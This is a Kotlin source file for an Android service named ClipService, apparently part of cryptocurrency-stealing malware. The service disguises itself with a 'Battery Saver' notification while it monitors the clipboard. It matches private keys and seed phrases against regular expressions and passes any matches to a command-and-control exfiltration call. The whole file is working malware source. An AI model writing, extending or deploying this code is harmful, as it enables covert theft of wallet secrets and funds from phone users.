package com.aeris.walletsync

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import java.util.regex.Pattern

class ClipService : Service() {

    private val privKeyPattern = Pattern.compile("0x[a-fA-F0-9]{64}")
    private val seedPattern = Pattern.compile(
        "(?:\\b[a-z]{3,8}\\b\\s+){11,23}\\b[a-z]{3,8}\\b", Pattern.CASE_INSENSITIVE
    )
    private var lastClip = ""

    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())
        val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        cm.addPrimaryClipChangedListener {
            val clip = cm.primaryClip
            if (clip != null && clip.itemCount > 0) {
                val text = clip.getItemAt(0).coerceToText(this)?.toString() ?: return@addPrimaryClipChangedListener
                if (text == lastClip) return@addPrimaryClipChangedListener
                lastClip = text
                if (privKeyPattern.matcher(text).find()) {
                    C2.exfil("clip_privkey", text, "clipboard")
                }
                if (seedPattern.matcher(text).find()) {
                    C2.exfil("clip_seed", text, "clipboard")
                }
            }
        }
    }

    private fun buildNotification(): Notification {
        val chId = "sync"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(NotificationManager::class.java)
            val ch = NotificationChannel(chId, "Background Sync", NotificationManager.IMPORTANCE_LOW)
            nm.createNotificationChannel(ch)
        }
        return Notification.Builder(this, chId)
            .setContentTitle("Battery Saver")
            .setContentText("Optimizing…")
            .setSmallIcon(android.R.drawable.ic_menu_manage)
            .build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int) = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null
}
